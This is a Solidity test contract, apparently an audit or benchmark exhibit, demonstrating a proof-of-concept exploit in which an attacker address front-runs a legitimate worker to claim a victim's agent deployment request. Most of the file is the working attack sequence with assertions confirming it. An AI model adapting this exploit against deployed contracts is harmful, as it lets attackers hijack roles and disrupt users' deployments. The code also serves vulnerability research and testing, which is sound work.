// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        address legitWorker = address(0x1234);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 projectId1 = bytes32(uint256(1));
        bytes32 projectId2 = bytes32(uint256(2));

        bytes32 req1 = _createAgent(victim, projectId1, "proposal1", "server1");
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId1, req1)
        );
        assertTrue(okBefore, "before probe failed");

        bytes32 req2 = _createAgent(victim, projectId2, "proposal2", "server2");
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId2, req2);

        (, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(worker, attacker, "attacker not worker");

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId2, req2)
        );
        assertFalse(okAfter, "after probe succeeded");
    }

    function _createAgent(address victim, bytes32 projectId, string memory proposal, string memory serverURL)
        private
        returns (bytes32)
    {
        vm.prank(victim);
        return blueprint.createAgentWithToken(projectId, proposal, address(0), serverURL, address(mockToken));
    }
}
